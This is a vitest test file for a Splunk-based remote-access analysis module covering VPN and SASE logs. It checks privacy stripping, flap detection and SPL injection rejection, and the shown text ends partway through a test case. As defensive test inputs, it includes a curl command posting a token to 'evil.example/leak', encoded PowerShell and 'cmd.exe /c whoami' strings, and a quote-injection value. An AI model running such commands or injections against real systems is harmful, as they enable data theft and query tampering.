import { readFileSync } from "node:fs";
import { afterEach, describe, expect, it, vi } from "vitest";
import { protocolConfigClient } from "../../../data/evidenceConfig";
import {
  SearchAccessDeniedError,
  type SearchClient,
} from "../../../data/searchClient";
import type {
  BaseProtocolProfile,
  ProtocolConfiguration,
  ProtocolRequest,
} from "../../shared/contract";
import {
  assertNoForbiddenFieldsInSpl,
  LENS_FIELD_ALLOWLISTS,
  LENS_ROW_EXPANSION_ONLY_FIELDS,
  projectRowToLensAllowlist,
} from "../../shared/fields";
import { readProtocolConfiguration } from "../../shared/runner";
import {
  buildRemoteSaseAnalysis,
  buildRemoteSaseAsaVpnSearch,
  buildRemoteSaseGlobalProtectSearch,
  buildRemoteSaseNvmSearch,
  buildRemoteSaseRawEventsUrl,
  buildRemoteSaseRowExpansionSearch,
  buildRemoteSaseUmbrellaSearch,
  buildRemoteSaseZscalerSearch,
  fetchRemoteSaseRowExpansion,
  investigateRemoteSase,
  makeRemoteSaseRowId,
  normalizeRemoteSaseRow,
  REMOTE_SASE_EXPANSION_FIELDS,
  REMOTE_SASE_OVERVIEW_FIELDS,
  resolveRemoteSaseThresholds,
  sanitizeProcessName,
  summarizeRemoteSase,
  validateRemoteSaseExtra,
} from "./index";

const EARLIEST = 1732752000;
const LATEST = 1732752600;
const ITEM_ID_RE = /^[A-Za-z0-9._:/-]{1,128}$/;

function makeProfile(
  overrides: Partial<BaseProtocolProfile> = {},
): BaseProtocolProfile {
  return {
    id: "rs-corp-1",
    source: "protocol_remote_sase",
    lens: "remote_sase",
    scope: "prod:remote",
    index: "sase_vpn",
    observer: "sase-collector-01",
    validFrom: EARLIEST - 3600,
    validUntil: LATEST + 3600,
    ...overrides,
  };
}

function makeRequest(
  overrides: Partial<ProtocolRequest> = {},
): ProtocolRequest {
  return {
    version: 1,
    lens: "remote_sase",
    scope: "prod:remote",
    earliest: EARLIEST,
    latest: LATEST,
    ...overrides,
  };
}

function loadRawNdjson(relPath: string): Record<string, unknown>[] {
  return readFileSync(relPath, "utf8")
    .trim()
    .split("\n")
    .map((line) => JSON.parse(line) as Record<string, unknown>);
}

describe("validateRemoteSaseExtra", () => {
  it("accepts valid sourceKind and integer thresholds and rejects unknown keys or invalid values", () => {
    expect(validateRemoteSaseExtra(undefined)).toBeUndefined();
    expect(
      validateRemoteSaseExtra({
        sourceKind: "auto",
        blockWarnCount: 1,
        flapWarnCount: 2,
        latencyWarnMs: 250,
      }),
    ).toEqual({
      sourceKind: "auto",
      blockWarnCount: 1,
      flapWarnCount: 2,
      latencyWarnMs: 250,
    });

    for (const kind of [
      "umbrella",
      "zscaler",
      "asa_vpn",
      "globalprotect",
      "nvm",
    ] as const) {
      expect(validateRemoteSaseExtra({ sourceKind: kind })).toEqual({
        sourceKind: kind,
      });
    }

    expect(() => validateRemoteSaseExtra({ unknownFlag: true })).toThrow(
      /Unsupported remote_sase profile extra configuration key/,
    );
    expect(() => validateRemoteSaseExtra({ sourcetype: "cisco:asa" })).toThrow(
      /Unsupported remote_sase profile extra configuration key/,
    );
    expect(() =>
      validateRemoteSaseExtra({ sourceKind: "forticlient" as never }),
    ).toThrow(/remote_sase extra\.sourceKind/);
    expect(() => validateRemoteSaseExtra({ blockWarnCount: 0 })).toThrow(
      /remote_sase extra\.blockWarnCount/,
    );
    expect(() => validateRemoteSaseExtra({ flapWarnCount: 1.5 })).toThrow(
      /remote_sase extra\.flapWarnCount/,
    );
    expect(() => validateRemoteSaseExtra({ latencyWarnMs: 60_001 })).toThrow(
      /remote_sase extra\.latencyWarnMs/,
    );
    expect(() => validateRemoteSaseExtra({ lossWarnPct: 2 })).toThrow(
      /Unsupported remote_sase profile extra configuration key/,
    );
  });
});

describe("SPL safety, head-before-table, ASA/NVM rules, and overview privacy boundary", () => {
  it("builds Overview SPL for all 5 sources with head-before-table, NO identity fields, NO LOGIN, and passes assertNoForbiddenFieldsInSpl", () => {
    const builders = [
      buildRemoteSaseUmbrellaSearch({ index: "sase_vpn", maxRows: 256 }),
      buildRemoteSaseZscalerSearch({ index: "sase_vpn", maxRows: 256 }),
      buildRemoteSaseAsaVpnSearch({ index: "sase_vpn", maxRows: 256 }),
      buildRemoteSaseGlobalProtectSearch({ index: "sase_vpn", maxRows: 256 }),
      buildRemoteSaseNvmSearch({ index: "sase_vpn", maxRows: 256 }),
    ];

    for (const spl of builders) {
      const headIdx = spl.indexOf("| head 257");
      const tableIdx = spl.indexOf("| table ");
      expect(headIdx).toBeGreaterThan(0);
      expect(tableIdx).toBeGreaterThan(headIdx);
      expect(spl).not.toMatch(
        /\b(?:user|user_name|username|src_user_name|src_user|dest_user|login|password|cookie|uri_query|_raw|url)\b/i,
      );
      expect(spl).not.toContain('IN ("LOGIN")');
      assertNoForbiddenFieldsInSpl("remote_sase", spl);
      const table = spl.slice(tableIdx);
      expect(table).not.toMatch(/\b(?:src_ip|private_ip|public_ip)\b/);
    }
    expect(builders[3]).not.toMatch(/\b(?:description|opaque)\b/);

    const allow = LENS_FIELD_ALLOWLISTS.remote_sase;
    for (const f of REMOTE_SASE_OVERVIEW_FIELDS) {
      expect(allow.includes(f)).toBe(true);
    }
    expect(REMOTE_SASE_OVERVIEW_FIELDS.includes("src_user" as never)).toBe(
      false,
    );
    expect(REMOTE_SASE_OVERVIEW_FIELDS.includes("user_name" as never)).toBe(
      false,
    );
    expect(REMOTE_SASE_OVERVIEW_FIELDS.includes("username" as never)).toBe(
      false,
    );
    expect(REMOTE_SASE_OVERVIEW_FIELDS.includes("private_ip" as never)).toBe(
      false,
    );
    expect(REMOTE_SASE_OVERVIEW_FIELDS.includes("public_ip" as never)).toBe(
      false,
    );
  });

  it("strips user_name/username/user/src_user_name without includeRowExpansion and never leaks fixture identities into Overview analysis", () => {
    const umbrellaRows = loadRawNdjson(
      "fixtures/protocols/remote_sase/umbrella_unverified.ndjson",
    );
    const zscalerRows = loadRawNdjson(
      "fixtures/protocols/remote_sase/zscaler_unverified.ndjson",
    );
    const asaRows = loadRawNdjson(
      "fixtures/protocols/remote_sase/asa_vpn_unverified.ndjson",
    );
    const gpRows = loadRawNdjson(
      "fixtures/protocols/remote_sase/globalprotect_unverified.ndjson",
    );
    const nvmRows = loadRawNdjson(
      "fixtures/protocols/remote_sase/nvm_flowdata.ndjson",
    );
    const leakRows = loadRawNdjson(
      "fixtures/protocols/remote_sase/remote_sase_privacy_leak_negative.ndjson",
    );

    for (const raw of leakRows) {
      const projected = projectRowToLensAllowlist("remote_sase", raw);
      expect(projected.user).toBeUndefined();
      expect(projected.user_name).toBeUndefined();
      expect(projected.username).toBeUndefined();
      expect(projected.src_user_name).toBeUndefined();
      expect(projected.src_user).toBeUndefined();
      expect(projected.dest_user).toBeUndefined();
      expect(projected.login).toBeUndefined();
      expect(projected.password).toBeUndefined();
      expect(projected.cookie).toBeUndefined();
      expect(projected.uri_query).toBeUndefined();
      expect(projected._raw).toBeUndefined();
      expect(projected.parg).toBeUndefined();
      expect(projected.process_arguments).toBeUndefined();
    }

    const allEvents = [
      ...umbrellaRows.map((r) => normalizeRemoteSaseRow(r, "umbrella")),
      ...zscalerRows.map((r) => normalizeRemoteSaseRow(r, "zscaler")),
      ...asaRows.map((r) => normalizeRemoteSaseRow(r, "asa_vpn")),
      ...gpRows.map((r) => normalizeRemoteSaseRow(r, "globalprotect")),
      ...nvmRows.map((r) => normalizeRemoteSaseRow(r, "nvm")),
      ...leakRows.map((r) => normalizeRemoteSaseRow(r, "umbrella")),
    ]
      .filter((e): e is NonNullable<typeof e> => Boolean(e))
      .map((event) => ({ event, indexName: "sase_vpn" }));

    const result = buildRemoteSaseAnalysis({
      events: allEvents,
      thresholds: resolveRemoteSaseThresholds(makeProfile()),
      earliest: EARLIEST,
      latest: LATEST,
      outcomes: [
        {
          source: "protocol_remote_sase",
          profile: "rs-corp-1",
          state: "complete",
        },
      ],
      capped: false,
    });

    const serialized = JSON.stringify(result);
    for (const leaked of [
      "alice.remote",
      "bob.remote",
      "carol.remote",
      "dana.remote",
      "erik.remote",
      "frank.remote",
      "grace.remote",
      "henry.remote",
      "irene.remote",
      "jack.remote",
      "kate.nvm",
      "leo.nvm",
      "secret_sase_user",
      "secret_sase_user_name",
      "secret_sase_username",
      "secret_sase_src_user_name",
      "FORBIDDEN_SRC_USER_LEAK",
      "FORBIDDEN_DEST_USER_LEAK",
      "FORBIDDEN_LOGIN_LEAK",
      "FORBIDDEN_PASSWORD_LEAK",
      "FORBIDDEN_COOKIE_LEAK",
      "FORBIDDEN_URI_QUERY_LEAK",
      "FORBIDDEN_RAW_LEAK",
      "FORBIDDEN_PARG_LEAK",
      "FORBIDDEN_PROC_ARGS_LEAK",
      "--secret-token=should-never-appear",
      "Authorization:Bearer-xyz",
      "evil.example/leak",
      "mallory.remote",
    ]) {
      expect(serialized).not.toContain(leaked);
    }

    expect(result.verdictStatus).toBe("attention");
    expect(result.kpis).toHaveLength(4);
    expect(result.kpis.find((k) => k.id === "nvm-flows")?.value).toBe("2");
    expect(result.kpis.find((k) => k.id === "gateways-loss")?.value).toBe("1");
    expect(
      result.kpis.find((k) => k.id === "nvm-flows")?.sparkline?.length,
    ).toBe(12);
    for (const row of result.rows) {
      expect(row.actionReason.toLowerCase()).not.toMatch(/^(.+):\s+\1$/);
      expect(row.tunnelSummary.toLowerCase()).not.toMatch(/^(.+) · \1$/);
      expect(row.privateIp).toBeUndefined();
      expect(row.publicIp).toBeUndefined();
    }

    // ASA VPN row has no latency telemetry -> maxLatencyMs must be undefined (not 0)
    const asaRow = result.rows.find((r) => r.sourceKind === "asa_vpn");
    expect(asaRow).toBeDefined();
    expect(asaRow?.maxLatencyMs).toBeUndefined();

    // NVM clean basename is preserved, cmdline-like process name is stripped
    const nvmCleanRow = result.rows.find(
      (r) => r.sourceKind === "nvm" && r.gateway === "zoom-edge.corp.internal",
    );
    expect(nvmCleanRow?.processNames).toEqual(["zoom.exe"]);
    const nvmCmdlineRow = result.rows.find(
      (r) =>
        r.sourceKind === "nvm" && r.gateway === "app-gateway.corp.internal",
    );
    expect(nvmCmdlineRow?.processNames).toEqual([]);

    for (const row of result.rows) {
      expect(ITEM_ID_RE.test(row.id)).toBe(true);
      expect(row.id).toContain("__");
      expect(row.id).not.toContain("->");
    }
  });

  it("rejects cmdline-like process names in sanitizeProcessName", () => {
    expect(sanitizeProcessName("zoom.exe")).toBe("zoom.exe");
    expect(sanitizeProcessName("Cisco Secure Client")).toBe(
      "Cisco Secure Client",
    );
    expect(
      sanitizeProcessName(
        "/usr/bin/curl -X POST https://evil.example/leak?token=abc",
      ),
    ).toBeUndefined();
    expect(sanitizeProcessName("powershell.exe -enc AAAA==")).toBeUndefined();
    expect(sanitizeProcessName("cmd.exe /c whoami")).toBeUndefined();
  });

  it("allows ONLY the 4 LENS_ROW_EXPANSION_ONLY_FIELDS.remote_sase in opt-in single-row expansion and NEVER projects src_user", async () => {
    expect(
      [...(LENS_ROW_EXPANSION_ONLY_FIELDS.remote_sase ?? [])].sort(),
    ).toEqual([
      "private_ip",
      "public_ip",
      "src_ip",
      "src_user_name",
      "user",
      "user_name",
      "username",
    ]);

    const leakRaw = loadRawNdjson(
      "fixtures/protocols/remote_sase/remote_sase_privacy_leak_negative.ndjson",
    )[0];

    const expandedProjected = projectRowToLensAllowlist(
      "remote_sase",
      leakRaw,
      { includeRowExpansion: true },
    );
    expect(expandedProjected.user).toBe("secret_sase_user");
    expect(expandedProjected.user_name).toBe("secret_sase_user_name");
    expect(expandedProjected.username).toBe("secret_sase_username");
    expect(expandedProjected.src_user_name).toBe("secret_sase_src_user_name");
    // src_user, login, password, cookie, uri_query, _raw remain globally forbidden
    expect(expandedProjected.src_user).toBeUndefined();
    expect(expandedProjected.dest_user).toBeUndefined();
    expect(expandedProjected.login).toBeUndefined();
    expect(expandedProjected.password).toBeUndefined();
    expect(expandedProjected.cookie).toBeUndefined();
    expect(expandedProjected.uri_query).toBeUndefined();
    expect(expandedProjected._raw).toBeUndefined();

    expect(REMOTE_SASE_EXPANSION_FIELDS.includes("src_user" as never)).toBe(
      false,
    );

    const expSpl = buildRemoteSaseRowExpansionSearch({
      index: "sase_vpn",
      sourceKind: "asa_vpn",
      gateway: "asa-vpn-gw01.corp.local",
      tunnel: "RAVPN-Split",
      includeRowExpansion: true,
      maxRows: 32,
    });
    expect(expSpl).toContain('sourcetype="cisco:asa"');
    expect(expSpl).toMatch(
      /sourcetype="cisco:asa" \(mnemonics IN \([^)]*"113039"[^)]*\) OR message_id IN/,
    );
    expect(expSpl.indexOf("| where isnotnull(mnemonics)")).toBeGreaterThan(-1);
    expect(expSpl.indexOf("| where isnotnull(mnemonics)")).toBeLessThan(
      expSpl.indexOf("| head 17"),
    );
    const asaRaw = new URLSearchParams(
      buildRemoteSaseRawEventsUrl({
        index: "sase_vpn",
        sourceKind: "asa_vpn",
        sourcetypes: ["cisco:asa"],
        gateway: "asa-vpn-gw01.corp.local",
        earliest: 0,
        latest: 100,
      }).split("?")[1],
    ).get("q");
    expect(asaRaw).toMatch(/message_id IN \([^)]*"113039"/);
    expect(expSpl).toContain("| head 17");
    expect(expSpl).toContain("user_name");
    expect(() =>
      buildRemoteSaseRowExpansionSearch({
        index: "sase_vpn",
        sourceKind: "asa_vpn",
        gateway: "unknown-gateway",
        tunnel: "AnyConnect",
        includeRowExpansion: true,
      }),
    ).toThrow(/concrete gateway or tunnel key/i);
    const defaultTunnelSpl = buildRemoteSaseRowExpansionSearch({
      index: "sase_vpn",
      sourceKind: "umbrella",
      gateway: "sjc-dc-01",
      tunnel: "umbrella-sse",
      includeRowExpansion: true,
    });
    expect(defaultTunnelSpl).toContain('colo="sjc-dc-01"');
    expect(defaultTunnelSpl).not.toContain('tunnel="umbrella-sse"');
    expect(expSpl).not.toContain("src_user ");
    assertNoForbiddenFieldsInSpl("remote_sase", expSpl);

    const search = vi.fn().mockResolvedValue({
      rows: [
        {
          _time: EARLIEST + 60,
          sourcetype: "cisco:asa",
          gateway: "asa-vpn-gw01.corp.local",
          tunnel: "RAVPN-Split",
          user_name: "frank.remote",
          src_user: "SHOULD_BE_STRIPPED",
          private_ip: "10.90.1.44",
        },
      ],
      warnings: [],
      errors: [],
    });
    const expansion = await fetchRemoteSaseRowExpansion(
      { search },
      {
        profile: makeProfile(),
        row: {
          id: "asa_vpn__asa-vpn-gw01.corp.local__RAVPN-Split__terminated",
          sourceKind: "asa_vpn",
          gateway: "asa-vpn-gw01.corp.local",
          tunnel: "RAVPN-Split",
        },
        earliest: EARLIEST,
        latest: LATEST,
        signal: new AbortController().signal,
      },
    );
    expect(expansion.entries).toHaveLength(1);
    expect(expansion.entries[0]?.userName).toBe("frank.remote");
    expect(JSON.stringify(expansion)).not.toContain("SHOULD_BE_STRIPPED");
  });
});

describe("auto isolated searches, blocked/unavailable/capped, stale config, and raw URL", () => {
  afterEach(() => {
    vi.restoreAllMocks();
  });

  it("keeps auto fail-closed until SASE TAs are schema-qualified", async () => {
    const search = vi.fn().mockResolvedValue({
      rows: [],
      warnings: [],
      errors: [],
    });
    const res = await investigateRemoteSase(
      { search },
      makeRequest(),
      {
        profiles: [makeProfile({ extra: { sourceKind: "auto" } })],
        fingerprint: "fp-auto",
      },
      new AbortController().signal,
      { skipConfigRecheck: true },
    );
    expect(search).not.toHaveBeenCalled();
    expect(res.verdictStatus).toBe("not_covered");
    expect(res.coverageStatus).toBe("not_covered");
  });

  it("produces valid ITEM_ID strings <= 128 chars with __ (never ->)", () => {
    const longId = makeRemoteSaseRowId(
      "globalprotect",
      "pa-gp-gw01->edge.example.internal-very-long-gateway-hostname-01234567890",
      "gp-ssl-fallback-tunnel-east-us",
      "Certificate chain validation failed against enterprise intermediate CA",
    );
    expect(longId.length).toBeLessThanOrEqual(128);
    expect(ITEM_ID_RE.test(longId)).toBe(true);
    expect(longId).toContain("__");
    expect(longId).not.toContain("->");
  });

  it("never produces none_observed when blocked, unavailable, or capped", async () => {
    const deniedClient: SearchClient = {
      search: vi.fn(async () => {
        throw new SearchAccessDeniedError();
      }),
    };
    const profile = makeProfile({ extra: { sourceKind: "umbrella" } });
    const config: ProtocolConfiguration = {
      profiles: [profile],
      fingerprint: "fp-rs-denied",
    };

    const deniedRes = await investigateRemoteSase(
      deniedClient,
      makeRequest(),
      config,
      new AbortController().signal,
      { skipConfigRecheck: true },
    );
    expect(deniedRes.verdictStatus).toBe("unknown");
    expect(deniedRes.coverageStatus).toBe("unknown");
    expect(deniedRes.bannerState).toBe("blocked");

    const deniedSummary = await summarizeRemoteSase(
      deniedClient,
      makeRequest(),
      config,
      new AbortController().signal,
      { skipConfigRecheck: true },
    );
    expect(deniedSummary.status).toBe("unknown");

    const cappedEmpty = buildRemoteSaseAnalysis({
      events: [],
      thresholds: resolveRemoteSaseThresholds(profile),
      earliest: EARLIEST,
      latest: LATEST,
      outcomes: [
        {
          source: "protocol_remote_sase",
          profile: "rs-corp-1",
          state: "partial",
          capped: true,
        },
      ],
      capped: true,
    });
    expect(cappedEmpty.verdictStatus).toBe("unknown");
    expect(cappedEmpty.verdictStatus).not.toBe("none_observed");
  });

  it("detects stale configuration via mocked protocolConfigClient.readProtocolProfileDocument", async () => {
    vi.spyOn(
      protocolConfigClient,
      "readProtocolProfileDocument",
    ).mockResolvedValue({
      version: 1,
      profiles: [
        makeProfile({
          id: "rs-corp-updated",
          index: "other_sase_index",
          extra: { sourceKind: "umbrella", blockWarnCount: 5 },
        }),
      ],
    });

    const config = await readProtocolConfiguration({
      remote_sase: validateRemoteSaseExtra,
    });
    expect(config.profiles).toHaveLength(1);

    const search = vi.fn().mockResolvedValue({
      rows: [
        {
          _time: EARLIEST + 30,
          sourcetype: "cisco:secure:access",
          gateway: "iad1-swg-gw01",
          tunnel: "swg-ipsec-01",
          action: "Blocked",
          status: "blocked",
          reason: "Policy block",
        },
      ],
      warnings: [],
      errors: [],
    });

    const staleRes = await investigateRemoteSase(
      { search },
      makeRequest(),
      {
        profiles: [makeProfile({ extra: { sourceKind: "umbrella" } })],
        fingerprint: "fp-stale-before",
      },
      new AbortController().signal,
    );
    expect(staleRes.bannerState).toBe("stale_config");
    expect(staleRes.coverageLabel).toBe("Stale config");
    expect(staleRes.rows).toHaveLength(0);
  });

  it("quotes raw-events deep links with literal() and rejects injection characters", () => {
    const url = buildRemoteSaseRawEventsUrl({
      index: "sase_vpn",
      sourceKind: "asa_vpn",
      sourcetypes: ["cisco:asa"],
      gateway: "asa-vpn-gw01.corp.local",
      tunnel: "RAVPN-Split",
      earliest: EARLIEST,
      latest: LATEST,
    });
    const parsed = new URL(url, "https://splunk.local");
    const q = parsed.searchParams.get("q") ?? "";
    expect(q).toContain('sourcetype="cisco:asa"');
    expect(q).toContain('gateway="asa-vpn-gw01.corp.local"');
    expect(q).toContain('tunnel="RAVPN-Split"');

    expect(() =>
      buildRemoteSaseRawEventsUrl({
        index: "sase_vpn",
        sourceKind: "asa_vpn",
        sourcetypes: ["cisco:asa"],
        gateway: 'gw-01" OR "x"="x',
        earliest: EARLIEST,
        latest: LATEST,
      }),
    ).toThrow(/Invalid literal/);
  });

  it("H3: mixed auto (unsearched) + healthy nvm degrades verdict and excludes unsearched auto from coverageLabel", async () => {
    const nvmRows = loadRawNdjson(
      "fixtures/protocols/remote_sase/nvm_flowdata.ndjson",
    );
    const search = vi.fn().mockResolvedValue({
      rows: nvmRows,
      warnings: [],
      errors: [],
    });
    const config: ProtocolConfiguration = {
      profiles: [
        makeProfile({ id: "rs-auto", extra: { sourceKind: "auto" } }),
        makeProfile({
          id: "rs-nvm",
          index: "nvm_idx",
          extra: { sourceKind: "nvm" },
        }),
      ],
      fingerprint: "fp-mixed-auto-nvm",
    };

    const res = await investigateRemoteSase(
      { search },
      makeRequest(),
      config,
      new AbortController().signal,
      { skipConfigRecheck: true },
    );

    expect(search).toHaveBeenCalledTimes(1);
    const autoOutcome = res.outcomes.find((o) => o.profile === "rs-auto");
    expect(autoOutcome?.state).toBe("unavailable");
    expect(autoOutcome?.detail).toMatch(/Not searched/i);
    expect(res.coverageLabel).toBe("1 source");
    expect(res.verdictStatus).not.toBe("ok");
    expect(res.coverageStatus).toBe("attention");
    expect(res.bannerState).toBe("partial");
  });

  it("M8: does not count ordinary ASA VPN disconnects as flaps, but counts abnormal reasons and rapid reconnects", () => {
    const normalLogout = normalizeRemoteSaseRow(
      {
        _time: EARLIEST + 60,
        sourcetype: "cisco:asa",
        host: "asa-gw-01",
        mnemonics: "113019",
        reason: "User Requested",
      },
      "asa_vpn",
    );
    const ordinarySvcEnd = normalizeRemoteSaseRow(
      {
        _time: EARLIEST + 120,
        sourcetype: "cisco:asa",
        host: "asa-gw-01",
        mnemonics: "722023",
      },
      "asa_vpn",
    );
    const normalWebvpnEnd = normalizeRemoteSaseRow(
      {
        _time: EARLIEST + 180,
        sourcetype: "cisco:asa",
        host: "asa-gw-01",
        mnemonics: "716002",
        reason: "Idle Timeout",
      },
      "asa_vpn",
    );
    expect(normalLogout?.outcomeCategory).toBe("ok");
    expect(ordinarySvcEnd?.outcomeCategory).toBe("ok");
    expect(normalWebvpnEnd?.outcomeCategory).toBe("ok");

    const normalAnalysis = buildRemoteSaseAnalysis({
      events: [normalLogout!, ordinarySvcEnd!, normalWebvpnEnd!].map(
        (event) => ({ event, indexName: "sase_vpn" }),
      ),
      thresholds: resolveRemoteSaseThresholds(
        makeProfile({ extra: { sourceKind: "asa_vpn" } }),
      ),
      earliest: EARLIEST,
      latest: LATEST,
      outcomes: [
        {
          source: "protocol_remote_sase",
          profile: "rs-asa",
          state: "complete",
        },
      ],
      capped: false,
    });
    expect(normalAnalysis.kpis.find((k) => k.id === "vpn-flaps")?.value).toBe(
      "0",
    );
    expect(normalAnalysis.verdictStatus).toBe("unknown");
    expect(normalAnalysis.verdict.toLowerCase()).toContain("unqualified");

    // Abnormal reason -> flap
    const abnormalDisconnect = normalizeRemoteSaseRow(
      {
        _time: EARLIEST + 200,
        sourcetype: "cisco:asa",
        host: "asa-gw-01",
        mnemonics: "113019",
        reason: "Lost Carrier",
      },
      "asa_vpn",
    );
    expect(abnormalDisconnect?.outcomeCategory).toBe("flap");

    // Ordinary disconnect followed within 60s by connect on shared gateway/tunnel WITHOUT a per-session key -> NOT a flap
    const sharedGwDisc = normalizeRemoteSaseRow(
      {
        _time: EARLIEST + 300,
        sourcetype: "cisco:asa",
        gateway: "asa-gw-02",
        tunnel: "RAVPN-Split",
        mnemonics: "722023",
      },
      "asa_vpn",
    );
    const sharedGwConn = normalizeRemoteSaseRow(
      {
        _time: EARLIEST + 360,
        sourcetype: "cisco:asa",
        gateway: "asa-gw-02",
        tunnel: "RAVPN-Split",
        mnemonics: "722022",
      },
      "asa_vpn",
    );
    const noSessionKeyAnalysis = buildRemoteSaseAnalysis({
      events: [sharedGwDisc!, sharedGwConn!].map((event) => ({
        event,
        indexName: "sase_vpn",
      })),
      thresholds: resolveRemoteSaseThresholds(
        makeProfile({ extra: { sourceKind: "asa_vpn" } }),
      ),
      earliest: EARLIEST,
      latest: LATEST,
      outcomes: [
        {
          source: "protocol_remote_sase",
          profile: "rs-asa",
          state: "complete",
        },
      ],
      capped: false,
    });
    expect(
      noSessionKeyAnalysis.kpis.find((k) => k.id === "vpn-flaps")?.value,
    ).toBe("0");

    // Same per-session key disconnect + connect within 60s -> flap
    const rapidReconnectDisc = normalizeRemoteSaseRow(
      {
        _time: EARLIEST + 300,
        sourcetype: "cisco:asa",
        gateway: "asa-gw-02",
        tunnel: "RAVPN-Split",
        mnemonics: "722023",
        adm_session_key: "hash-user-a-session",
      },
      "asa_vpn",
    );
    const rapidReconnectConn = normalizeRemoteSaseRow(
      {
        _time: EARLIEST + 360,
        sourcetype: "cisco:asa",
        gateway: "asa-gw-02",
        tunnel: "RAVPN-Split",
        mnemonics: "722022",
        adm_session_key: "hash-user-a-session",
      },
      "asa_vpn",
    );
    const differentUserConn = normalizeRemoteSaseRow(
      {
        _time: EARLIEST + 330,
        sourcetype: "cisco:asa",
        gateway: "asa-gw-02",
        tunnel: "RAVPN-Split",
        mnemonics: "722022",
        adm_session_key: "hash-user-b-session",
      },
      "asa_vpn",
    );
    const reconnectAnalysis = buildRemoteSaseAnalysis({
      events: [
        rapidReconnectDisc!,
        rapidReconnectConn!,
        differentUserConn!,
      ].map((event) => ({
        event,
        indexName: "sase_vpn",
      })),
      thresholds: resolveRemoteSaseThresholds(
        makeProfile({ extra: { sourceKind: "asa_vpn" } }),
      ),
      earliest: EARLIEST,
      latest: LATEST,
      outcomes: [
        {
          source: "protocol_remote_sase",
          profile: "rs-asa",
          state: "complete",
        },
      ],
      capped: false,
    });
    expect(
      reconnectAnalysis.kpis.find((k) => k.id === "vpn-flaps")?.value,
    ).toBe("1");
    expect(reconnectAnalysis.verdictStatus).toBe("attention");
    expect(JSON.stringify(reconnectAnalysis.rows)).not.toContain(
      "hash-user-a-session",
    );

    // Server-side SPL computes adm_rapid_reconnect=0|1 without projecting any session/user key
    const asaSpl = buildRemoteSaseAsaVpnSearch({
      index: "sase_vpn",
      maxRows: 256,
    });
    expect(asaSpl).toContain("| streamstats current=f ");
    expect(asaSpl).toContain("adm_rr_cand=if(");
    expect(asaSpl).toContain(
      "adm_rapid_reconnect=if(adm_rr_cand==1 AND adm_rr_seq==1, 1, 0)",
    );
    expect(asaSpl).toContain(
      "| fields - adm_asa_tunnel adm_asa_key adm_asa_is_conn adm_asa_is_disc adm_next_conn_time adm_rr_cand adm_rr_seq ",
    );
    expect(asaSpl.slice(asaSpl.indexOf("| table "))).toContain(
      "adm_rapid_reconnect",
    );
    expect(asaSpl.slice(asaSpl.indexOf("| table "))).not.toContain(
      "adm_session_key",
    );

    const splRapidDisc = normalizeRemoteSaseRow(
      {
        _time: EARLIEST + 100,
        host: "asa-gw-03",
        sourcetype: "cisco:asa",
        gateway: "asa-gw-03",
        tunnel: "RAVPN-Split",
        mnemonics: "722023",
        action: "disconnected",
        adm_rapid_reconnect: "1",
      },
      "asa_vpn",
    );
    const splNormalDisc = normalizeRemoteSaseRow(
      {
        _time: EARLIEST + 400,
        host: "asa-gw-03",
        sourcetype: "cisco:asa",
        gateway: "asa-gw-03",
        tunnel: "RAVPN-Split",
        mnemonics: "722023",
        action: "disconnected",
        adm_rapid_reconnect: "0",
      },
      "asa_vpn",
    );
    const splReconnectAnalysis = buildRemoteSaseAnalysis({
      events: [
        { event: splRapidDisc!, indexName: "sase_vpn" },
        { event: splNormalDisc!, indexName: "sase_vpn" },
      ],
      thresholds: resolveRemoteSaseThresholds(
        makeProfile({ extra: { sourceKind: "asa_vpn", flapWarnCount: 1 } }),
      ),
      earliest: EARLIEST,
      latest: LATEST,
      outcomes: [
        {
          source: "protocol_remote_sase",
          profile: "rs-asa",
          state: "complete",
        },
      ],
      capped: false,
    });
    expect(
      splReconnectAnalysis.kpis.find((k) => k.id === "vpn-flaps")?.value,
    ).toBe("1");
    expect(splReconnectAnalysis.verdictStatus).toBe("attention");
  });

  it("M9: treats NVM-only results as flow context (not_covered gateway health, never healthy)", async () => {
    const nvmSpl = buildRemoteSaseNvmSearch({ index: "nvm_idx", maxRows: 256 });
    expect(nvmSpl).not.toContain('coalesce(action, "allowed")');
    expect(nvmSpl).not.toContain('coalesce(status, fsg, "ok")');

    const nvmRows = loadRawNdjson(
      "fixtures/protocols/remote_sase/nvm_flowdata.ndjson",
    );
    const search = vi.fn().mockResolvedValue({
      rows: nvmRows,
      warnings: [],
      errors: [],
    });
    const res = await investigateRemoteSase(
      { search },
      makeRequest(),
      {
        profiles: [makeProfile({ extra: { sourceKind: "nvm" } })],
        fingerprint: "fp-nvm-only",
      },
      new AbortController().signal,
      { skipConfigRecheck: true },
    );

    expect(res.verdictStatus).toBe("not_covered");
    expect(res.coverageStatus).toBe("not_covered");
    expect(res.verdict).toMatch(/flow context/i);
    expect(res.verdict).not.toMatch(/healthy/i);
    expect(res.rows.every((r) => r.status === "not_covered")).toBe(true);
    expect(res.matrixCells.every((c) => c.status === "not_covered")).toBe(true);
  });

  it("M10: raw-events drill-in URLs match per-kind gateway/tunnel fields and exclude synthesized default tunnels", () => {
    const cases: Array<{
      kind: "umbrella" | "zscaler" | "asa_vpn" | "globalprotect" | "nvm";
      sourcetype: string;
      gateway: string;
      defaultTunnel: string;
      realTunnel: string;
      expectedGwFields: string[];
      expectedTunFields: string[];
    }> = [
      {
        kind: "umbrella",
        sourcetype: "cisco:secure:access",
        gateway: "sjc-dc-01",
        defaultTunnel: "umbrella-sse",
        realTunnel: "swg-ipsec-01",
        expectedGwFields: ["gateway", "datacenter", "colo", "host"],
        expectedTunFields: ["tunnel", "tunnel_id", "vpn"],
      },
      {
        kind: "zscaler",
        sourcetype: "zscaler:zscalernss",
        gateway: "nyc3-zia-zen01",
        defaultTunnel: "z-tunnel",
        realTunnel: "zpa-mtunnel",
        expectedGwFields: [
          "gateway",
          "datacenter",
          "tunnel_gateway",
          "connector",
          "host",
        ],
        expectedTunFields: ["tunnel", "tunneltype", "vpn"],
      },
      {
        kind: "asa_vpn",
        sourcetype: "cisco:asa",
        gateway: "asa-gw-01",
        defaultTunnel: "AnyConnect",
        realTunnel: "RAVPN-Split",
        expectedGwFields: ["gateway", "dvc", "host"],
        expectedTunFields: ["tunnel", "tunnel_group", "Group", "signature"],
      },
      {
        kind: "globalprotect",
        sourcetype: "pan:globalprotect",
        gateway: "gp-portal-01",
        defaultTunnel: "GlobalProtect",
        realTunnel: "gp-ipsec",
        expectedGwFields: ["gateway", "portal", "dvc", "host"],
        expectedTunFields: ["tunnel", "tunnel_type", "vsys", "vpn"],
      },
      {
        kind: "nvm",
        sourcetype: "cisco:nvm:flowdata:v2",
